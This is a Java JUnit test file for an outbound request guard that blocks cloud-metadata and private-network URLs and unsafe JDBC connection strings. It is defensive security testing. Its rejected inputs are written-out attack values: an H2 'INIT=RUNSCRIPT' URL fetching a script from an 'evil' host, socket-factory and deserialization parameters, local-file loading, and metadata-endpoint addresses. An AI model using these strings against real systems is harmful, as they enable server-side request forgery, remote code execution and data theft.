package io.agenthub.server.security;

import java.net.URI;
import org.junit.jupiter.api.Test;

import static org.junit.jupiter.api.Assertions.*;

class OutboundGuardTest {

    @Test
    void alwaysBlocksCloudMetadataAndLinkLocalAddresses() {
        var guard = new OutboundGuard(false, "", true);

        assertThrows(IllegalArgumentException.class,
                () -> guard.checkHttpUri(URI.create("http://169.254.169.254/latest/meta-data"), "HTTP"));
        assertThrows(IllegalArgumentException.class,
                () -> guard.checkHttpUri(URI.create("http://metadata.google.internal"), "HTTP"));
        assertThrows(IllegalArgumentException.class,
                () -> guard.checkHttpUri(URI.create("http://metadata.goog"), "MCP"));
        assertThrows(IllegalArgumentException.class,
                () -> guard.checkHttpUri(URI.create("http://[fd00:ec2::254]"), "HTTP"));
        assertThrows(IllegalArgumentException.class,
                () -> guard.checkHttpUri(URI.create("http://0.0.0.0:8080"), "HTTP"));

        assertDoesNotThrow(() -> guard.checkHttpUri(URI.create("http://127.0.0.1:8080"), "HTTP"));
    }

    @Test
    void blocksPrivateNetworkWhenEnabledWithHostAllowlist() {
        var guard = new OutboundGuard(true, "10.0.0.5,.internal.example", true);

        assertThrows(IllegalArgumentException.class,
                () -> guard.checkHttpUri(URI.create("http://127.0.0.1:8080"), "HTTP"));
        assertThrows(IllegalArgumentException.class,
                () -> guard.checkHttpUri(URI.create("http://localhost:8080"), "HTTP"));
        assertThrows(IllegalArgumentException.class,
                () -> guard.checkHttpUri(URI.create("http://10.0.0.1:8080"), "HTTP"));
        assertThrows(IllegalArgumentException.class,
                () -> guard.checkHttpUri(URI.create("http://192.168.1.1:8080"), "MCP"));
        assertThrows(IllegalArgumentException.class,
                () -> guard.checkHttpUri(URI.create("http://100.64.0.1:8080"), "HTTP"));
        assertThrows(IllegalArgumentException.class,
                () -> guard.checkHttpUri(URI.create("http://[fc00::1]:8080"), "HTTP"));
        assertThrows(IllegalArgumentException.class,
                () -> guard.checkHttpUri(URI.create("http://app.local:8080"), "HTTP"));

        assertDoesNotThrow(() -> guard.checkHttpUri(URI.create("http://10.0.0.5:8080"), "HTTP"));
        assertDoesNotThrow(() -> guard.checkHttpUri(URI.create("https://api.internal.example"), "HTTP"));
        // 云元数据即使加入白名单仍无条件拦截
        var metaGuard = new OutboundGuard(true, "169.254.169.254", true);
        assertThrows(IllegalArgumentException.class,
                () -> metaGuard.checkHttpUri(URI.create("http://169.254.169.254"), "HTTP"));
    }

    @Test
    void validatesJdbcProtocolAllowlistAndBlocksDangerousParams() {
        var guard = new OutboundGuard(false, "", true);

        assertDoesNotThrow(() -> guard.checkJdbcUrl("jdbc:postgresql://db.example:5432/analytics?sslmode=require"));
        assertDoesNotThrow(() -> guard.checkJdbcUrl("jdbc:mysql://db.example:3306/sales?useSSL=true"));
        assertDoesNotThrow(() -> guard.checkJdbcUrl("jdbc:mariadb://db.example:3306/sales"));
        assertDoesNotThrow(() -> guard.checkJdbcUrl("jdbc:sqlserver://db.example:1433;databaseName=sales"));
        assertDoesNotThrow(() -> guard.checkJdbcUrl("jdbc:oracle:thin:@//db.example:1521/ORCL"));
        assertDoesNotThrow(() -> guard.checkJdbcUrl("jdbc:clickhouse://db.example:8123/default"));
        assertDoesNotThrow(() -> guard.checkJdbcUrl("jdbc:h2:mem:test;DB_CLOSE_DELAY=-1"));

        var embedded = assertThrows(IllegalArgumentException.class,
                () -> guard.checkJdbcUrl("jdbc:postgresql://db.example:5432/app?password=secret"));
        assertTrue(embedded.getMessage().contains("内嵌密码"), embedded.getMessage());

        assertThrows(IllegalArgumentException.class,
                () -> guard.checkJdbcUrl("jdbc:h2:mem:x;INIT=RUNSCRIPT FROM 'http://evil/p.sql'"));
        assertThrows(IllegalArgumentException.class,
                () -> guard.checkJdbcUrl("jdbc:h2:mem:x;TRACE_LEVEL_FILE=3"));
        assertThrows(IllegalArgumentException.class,
                () -> guard.checkJdbcUrl("jdbc:h2:file:/tmp/db"));
        assertThrows(IllegalArgumentException.class,
                () -> guard.checkJdbcUrl("jdbc:h2:tcp://evil:9092/~/test"));
        assertThrows(IllegalArgumentException.class,
                () -> guard.checkJdbcUrl("jdbc:postgresql://db.example:5432/app?socketFactory=org.example.Evil"));
        assertThrows(IllegalArgumentException.class,
                () -> guard.checkJdbcUrl("jdbc:postgresql://db.example:5432/app?loggerFile=/tmp/pwn"));
        assertThrows(IllegalArgumentException.class,
                () -> guard.checkJdbcUrl("jdbc:mysql://db.example:3306/app?autoDeserialize=true"));
        assertThrows(IllegalArgumentException.class,
                () -> guard.checkJdbcUrl("jdbc:mysql://db.example:3306/app?allowLoadLocalInfile=true"));
        assertThrows(IllegalArgumentException.class,
                () -> guard.checkJdbcUrl("jdbc:sqlite:/tmp/test.db"));
        assertThrows(IllegalArgumentException.class,
                () -> guard.checkJdbcUrl("jdbc:postgresql://db.example:5432/app\n?sslmode=disable"));

        var strictGuard = new OutboundGuard(true, "", false);
        assertThrows(IllegalArgumentException.class,
                () -> strictGuard.checkJdbcUrl("jdbc:h2:mem:test;DB_CLOSE_DELAY=-1"));
    }
}
